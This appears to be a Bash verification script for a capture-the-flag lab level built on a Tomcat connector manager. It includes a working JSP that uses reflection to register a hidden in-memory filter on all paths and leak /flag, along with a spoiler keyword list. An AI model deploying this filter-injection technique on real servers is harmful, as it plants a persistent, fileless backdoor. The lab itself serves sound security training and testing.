#!/usr/bin/env bash
# 第 40 关验收：正常业务 / 负对照 / 预期链（探针页面把过滤器装入控制台）/ 隔离 / 无剧透 / 重启与重置 / 清理
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$HERE/../../../..//infra/lib.sh"
lab_begin "$HERE" 18240

CJ="$TMP/cookies.txt"
auth() { curl -sS -b "$CJ" -c "$CJ" "$@"; }
code() { curl -sS -o /dev/null -w '%{http_code}' "$@"; }
code_auth() { auth -o /dev/null -w '%{http_code}' "$@"; }
login() { auth -o /dev/null -w '%{http_code}' -d 'username=appdev&password=Anvil%402026' "$BASE/manager/html/login"; }
ctn() { docker ps -qf name=anvil-40 | head -1; }
ctn_run() { docker exec "$(ctn)" sh -c "$1"; }
probe() { auth -o /dev/null -w '%{http_code}' -F "probeFile=@$1;filename=$2" "$BASE/manager/html/deploy"; }

cat > "$TMP/probe-inject.jsp" <<'JSP'
<%@ page contentType="text/plain;charset=UTF-8" %><%@ page import="java.lang.reflect.*,java.util.*,javax.servlet.*,org.apache.catalina.*,org.apache.catalina.core.*,org.apache.tomcat.util.descriptor.web.*" %>
<%! public static class G implements javax.servlet.Filter {
  public void init(FilterConfig c) {}
  public void doFilter(ServletRequest rq, ServletResponse rp, FilterChain ch) throws java.io.IOException, javax.servlet.ServletException {
    if ("1".equals(rq.getParameter("probe_ok"))) {
      String f = new String(java.nio.file.Files.readAllBytes(java.nio.file.Paths.get("/flag")), "UTF-8").trim();
      rp.getWriter().print("FILTER-OK[" + f + "]");
      return;
    }
    ch.doFilter(rq, rp);
  }
  public void destroy() {}
} %>
<%
  ServletContext sc = getServletContext();
  Field f1 = sc.getClass().getDeclaredField("context"); f1.setAccessible(true);
  Object appCtx = f1.get(sc);
  Field f2 = appCtx.getClass().getDeclaredField("context"); f2.setAccessible(true);
  StandardContext self = (StandardContext) f2.get(appCtx);
  Host host = (Host) self.getParent();
  StandardContext root = (StandardContext) host.findChild("");
  FilterDef def = new FilterDef();
  def.setFilterName("probeGuard");
  def.setFilter(new G());
  def.setFilterClass(G.class.getName());
  root.addFilterDef(def);
  FilterMap map = new FilterMap();
  map.setFilterName("probeGuard");
  map.addURLPattern("/*");
  root.addFilterMap(map);
  Constructor<?> c = Class.forName("org.apache.catalina.core.ApplicationFilterConfig").getDeclaredConstructor(Context.class, FilterDef.class);
  c.setAccessible(true);
  Field f3 = StandardContext.class.getDeclaredField("filterConfigs"); f3.setAccessible(true);
  ((Map) f3.get(root)).put("probeGuard", c.newInstance(root, def));
  out.print("connector probe ok");
%>
JSP
cat > "$TMP/probe-benign.jsp" <<'JSP'
<%@ page contentType="text/plain;charset=UTF-8" %><% out.print("connector probe ok"); %>
JSP
printf 'plain text connector\n' > "$TMP/probe.txt"

echo "== 第 40 关 · Anvil Ops 连接器管理台 =="
lab_down; lab_up; lab_wait /healthz 120 0.5

printf '\n[1] 正常业务\n'
assert_eq "$(code "$BASE/manager/html")" "302" "未登录访问管理台跳转登录页"
assert_contains "$(curl -sS "$BASE/manager/html/login")" "连接器管理台" "登录页渲染管理台标题"
assert_eq "$(code -d 'username=appdev&password=wrong' "$BASE/manager/html/login")" "401" "错误口令被拒绝"
assert_eq "$(login)" "302" "账号登录成功并跳转管理台"
console=$(auth "$BASE/manager/html")
assert_contains "$console" "Connectors" "管理台渲染连接器表"
assert_contains "$console" "部署连接器" "管理台渲染部署区"
assert_contains "$console" "当前过滤链" "管理台显示当前过滤链"
assert_contains "$console" "累计请求" "管理台显示请求计数"
assert_contains "$console" "Apache Tomcat/9" "平台信息显示真实容器版本"
assert_eq "$(code -b "$CJ" "$BASE/manager/css/manager.css")" "200" "管理台样式表可加载"
assert_contains "$(auth "$BASE/manager/html/filters")" "encoding" "过滤链页列出内置过滤器"
assert_contains "$(auth "$BASE/manager/html/cleanup")" "History" "清理计划页渲染清理记录"
assert_contains "$(auth "$BASE/manager/html/status")" "过滤器数量" "服务状态显示过滤器数量"
assert_contains "$(auth "$BASE/manager/html/help")" "连接器部署流程" "部署说明页渲染业务步骤"
assert_eq "$(curl -sS "$BASE/healthz")" "ok" "健康检查返回 ok"
assert_eq "$(probe "$TMP/probe-benign.jsp" probe.jsp)" "302" "正常探针页面部署并探测"
assert_eq "$(ctn_run 'ls /usr/local/tomcat/webapps/ROOT/probes | wc -l')" "0" "探测后临时探针页面已清理"
cpath=$(auth "$BASE/manager/html" | grep -o '/manager/html/connector?id=[0-9a-f]*' | head -1)
assert_contains "$(auth "$BASE$cpath")" "Health Probe" "连接器详情页渲染探测记录"
assert_contains "$(auth "$BASE$cpath")" "HTTP 200" "探测记录显示成功状态码"

printf '\n[2] 负对照\n'
assert_eq "$(code -X POST -F "probeFile=@$TMP/probe-benign.jsp;filename=probe.jsp" "$BASE/manager/html/deploy")" "401" "未登录部署连接器被拒绝"
assert_eq "$(code "$BASE/manager/html/filters")" "302" "未登录访问过滤链跳转登录页"
assert_eq "$(probe "$TMP/probe.txt" probe.txt)" "403" "非 jsp 探针被拒绝"
assert_eq "$(ctn_run 'ls /usr/local/tomcat/webapps/ROOT/probes | wc -l')" "0" "被拒绝的探针没有落盘"
assert_eq "$(probe "$TMP/probe-benign.jsp" probe.jsp)" "302" "只做探测的页面正常通过"
assert_not_contains "$(auth "$BASE/manager/html/filters")" "probeGuard" "普通探针不会往过滤链里加东西"
assert_not_contains "$(auth "$BASE/manager/html?probe_ok=1")" "FILTER-OK" "没有注入时特殊参数取不到额外内容"

printf '\n[3] 预期利用\n'
assert_eq "$(probe "$TMP/probe-inject.jsp" probe.jsp)" "302" "注入型探针部署并执行"
chain=$(auth "$BASE/manager/html/filters")
assert_contains "$chain" "probeGuard" "过滤链里出现探针注册的过滤器"
assert_contains "$chain" "/*" "过滤器映射到全部路径"
assert_eq "$(ctn_run 'ls /usr/local/tomcat/webapps/ROOT/probes | wc -l')" "0" "探针页面已删除"
assert_eq "$(code_auth "$BASE/manager/html")" "200" "注入后管理台仍可用"
auth "$BASE/manager/html?probe_ok=1" -o "$TMP/leak.bin" -sS
assert_eq "$(grep -a -c -- "$FLAG" "$TMP/leak.bin" || true)" "1" "过滤器在请求里返回目标内容"
assert_eq "$(ctn_run 'cat /flag')" "$FLAG" "返回内容与容器内目标文件逐字符一致"

printf '\n[4] 隔离\n'
assert_eq "$(code "$BASE/flag")" "404" "目标文件不在 Web 根下"
assert_eq "$(code "$BASE/WEB-INF/web.xml")" "404" "部署描述不可直接下载"
auth "$BASE/manager/html" -o "$TMP/page.html" -sS
assert_eq "$(grep -a -c -- "$FLAG" "$TMP/page.html" || true)" "0" "普通页面不回显目标内容"
assert_eq "$(ctn_run 'stat -c %a /flag')" "444" "目标文件只读"
assert_eq "$(code "$BASE/manager/html/filters")" "302" "过滤链页需要登录"
assert_eq "$(ctn_run 'ls /usr/local/tomcat/webapps/ROOT/probes | wc -l')" "0" "探针目录没有遗留文件"

printf '\n[5] 无剧透\n'
spoil='CVE-|CWE-|漏洞|绕过|bypass|webshell|payload|exploit|flag\{|提权|攻击链|内存马|反序列化'
auth "$BASE/manager/html/filters" -o "$TMP/page-filters.html" -sS
hits=$(grep -Eo "$spoil" "$TMP/page-filters.html" | sort -u | tr '\n' ' ' || true)
if [ -z "$hits" ]; then ok "过滤链页无机制关键词"; else bad "过滤链页命中关键词：$hits"; fi
hits=$(grep -Eo 'CVE-|CWE-|漏洞|绕过|bypass|webshell|payload|exploit|提权|攻击链|内存马|反序列化' "$HERE/statement.md" | sort -u | tr '\n' ' ' || true)
if [ -z "$hits" ]; then ok "题面不含机制关键词"; else bad "题面命中关键词：$hits"; fi
hits=$(grep -Eo 'filterConfigs|addFilterDef|StandardContext|WEB-INF|/probes' "$HERE/statement.md" | sort -u | tr '\n' ' ' || true)
if [ -z "$hits" ]; then ok "题面不含实现细节"; else bad "题面命中实现细节：$hits"; fi
if [ -f "$HERE/statement.md" ]; then ok "题面文件存在"; else bad "题面文件缺失"; fi
if [ -f "$HERE/writeup.md" ]; then ok "WriteUp 存在"; else bad "WriteUp 缺失"; fi
if [ -f "$HERE/checks/solve.sh" ]; then ok "验收脚本存在"; else bad "验收脚本缺失"; fi

printf '\n[6] 重启与重置\n'
docker restart "$(ctn)" >/dev/null 2>&1
lab_wait /healthz 120 0.5
assert_eq "$(login)" "302" "容器重启后重新登录"
assert_not_contains "$(auth "$BASE/manager/html/filters")" "probeGuard" "重启后过滤器从过滤链里消失"
auth "$BASE/manager/html?probe_ok=1" -o "$TMP/after.bin" -sS
assert_eq "$(grep -a -c -- "$FLAG" "$TMP/after.bin" || true)" "0" "重启后特殊参数取不到目标内容"
lab_reset
lab_wait /healthz 120 0.5
assert_eq "$(login)" "302" "重置后重新登录"
assert_eq "$(probe "$TMP/probe-inject.jsp" probe.jsp)" "302" "重置后重新部署注入型探针"
auth "$BASE/manager/html?probe_ok=1" -o "$TMP/leak2.bin" -sS
assert_eq "$(grep -a -c -- "$FLAG" "$TMP/leak2.bin" || true)" "1" "重置后仍能取回目标内容"

printf '\n[7] 清理\n'
lab_down
assert_eq "$(docker ps -a --format '{{.Names}}' | grep -c 'anvil-40' || true)" "0" "测试后容器已清理"
assert_eq "$(grep -c '127.0.0.1:' "$HERE/docker/docker-compose.yaml")" "1" "服务只绑定本机回环地址"
assert_eq "$(grep -c 'no-new-privileges' "$HERE/docker/docker-compose.yaml")" "1" "容器带 no-new-privileges"

lab_finish
